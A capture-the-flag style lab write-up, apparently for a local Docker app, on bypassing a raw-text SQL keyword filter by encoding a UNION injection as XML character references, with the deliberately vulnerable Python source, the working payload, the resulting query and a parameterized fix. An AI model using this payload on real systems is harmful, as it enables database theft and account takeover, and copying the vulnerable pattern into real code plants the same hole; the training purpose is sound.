# SQL injection with filter bypass via XML encoding

## 1. Origin and objective

This lab follows [PortSwigger's XML encoding filter bypass lab](https://portswigger.net/web-security/sql-injection/lab-sql-injection-with-filter-bypass-via-xml-encoding). The endpoint accepts XML. A raw-text filter blocks SQL keywords, but the XML parser later decodes character references before a value reaches SQL. Retrieve the administrator password and log in as `administrator`.

## 2. Build and baseline

Run inside this lab directory:

```powershell
docker compose up --build -d
```

Open `http://localhost:8504`. A normal request is:

```http
POST /product/stock HTTP/1.1
Content-Type: application/xml

<stockCheck>
  <productId>1</productId>
  <storeId>1</storeId>
</stockCheck>
```

The local app uses Python XML parsing and SQLite; it models the vulnerability rather than reproducing the original database vendor.

## 3. Source analysis and root cause

| Stage | Local source and role |
| --- | --- |
| Untrusted source | Raw body from `await request.text()` in `check_stock()`. |
| First check | A substring filter blocks `UNION`, `SELECT`, `--`, and quote in raw text. |
| Transformation | `ET.fromstring(raw)` parses XML; `root.findtext("storeId")` returns decoded text. |
| Dangerous sink | The decoded `store` is concatenated into SQL and passed to `db.execute(sql)`. |
| Impact | The union query can read the password; administrator login marks the lab solved. |

The filter and SQL sink see different representations. Numeric XML references conceal blocked characters from the raw-text check, then the parser turns them into SQL syntax. The root cause is relying on a blacklist before canonicalization and then building a query dynamically.

The relevant code from `check_stock()` makes the source-to-sink path concrete. The markers point to the raw request, pre-parse filter, XML decoding, dynamic query construction, and execution sink:

```python
raw = await request.text()                                          # [1]
if any(token in raw.upper() for token in ("UNION", "SELECT", "--", "'")):
    return web.Response(
        text=layout(home_body(), "Request blocked: potential attack detected."),
        status=403,
        content_type="text/html",
    )                                                               # [2]

try:
    root = ET.fromstring(raw)                                       # [3]
    product = root.findtext("productId", "")
    store = root.findtext("storeId", "")                           # [4]
    sql = (
        "SELECT stock FROM stock WHERE product_id = "
        f"{product} AND store_id = {store}"                        # [5]
    )
    with sqlite3.connect(":memory:") as db:
        db.execute("CREATE TABLE stock (product_id INTEGER, store_id INTEGER, stock INTEGER)")
        db.execute("CREATE TABLE users (username TEXT, password TEXT)")
        # Seed rows, then execute the constructed statement.
        rows = db.execute(sql).fetchall()                            # [6]
except ET.ParseError:
    message = "Invalid XML document."
except sqlite3.Error:
    message = "0 units"
```

1. The XML request body is controlled by the client.
2. The denylist checks the raw representation only. It does not reject encoded spellings that will become SQL tokens later.
3. `ET.fromstring()` parses XML and decodes numeric character references.
4. `findtext()` returns the decoded field value, after the raw-body filter has already run.
5. The decoded values are interpolated into SQL grammar instead of bound as data.
6. `execute()` is the dangerous sink. The local app actually runs this query in SQLite, unlike the OOB simulations, so it can return the selected password.

```mermaid
flowchart LR
    A["Attacker XML body"] --> B["Raw keyword filter"]
    B --> C["XML parser decodes entities"]
    C --> D["Untrusted storeId"]
    D --> E["SQL concatenation"]
    E --> F["Database executes UNION"]
    F --> G["Password returned"]
    G --> H["Administrator login"]
```

## 4. Reproduce the issue

### Step 1 — Capture a valid request

Submit the stock form and intercept `POST /product/stock`. The local query interpolates `storeId`, so use that field as the probe point.

### Step 2 — Observe the filter

Put `1 UNION SELECT password FROM users` directly in `storeId`. The filter blocks the request because the raw body contains `UNION`.

### Step 3 — Encode SQL tokens as XML character references

Use:

```xml
<stockCheck>
  <productId>1</productId>
  <storeId>1&#x20;&#x55;&#x4E;&#x49;&#x4F;&#x4E;&#x20;&#x53;&#x45;&#x4C;&#x45;&#x43;&#x54;&#x20;password&#x20;&#x46;&#x52;&#x4F;&#x4D;&#x20;users</storeId>
</stockCheck>
```

These references decode to `1 UNION SELECT password FROM users`. The raw filter does not see the literal SQL tokens; after parsing, the query becomes:

```sql
SELECT stock FROM stock WHERE product_id = 1 AND store_id = 1
UNION SELECT password FROM users
```

Each SELECT returns one column, so the UNION shape matches. The local response displays the password. This payload is specific to this local query; the live PortSwigger request can differ.

### Step 4 — Complete the objective

Log in as `administrator` with the recovered password. Successful authentication sets the solved state.

## 5. Safe implementation

Parse and validate the decoded fields, then bind them as values:

```python
root = ET.fromstring(raw)
product_id = int(root.findtext("productId", ""))
store_id = int(root.findtext("storeId", ""))

cursor.execute(
    "SELECT stock FROM stock WHERE product_id = ? AND store_id = ?",
    (product_id, store_id),
)
```

A strict XML schema and input-size limits add validation. Keyword filters do not replace parameterized queries.

## 6. Conclusion

XML decoding changes the representation after the filter has run. The decoded attacker-controlled value reaches dynamic SQL. Validate parsed values and parameterize the database query.
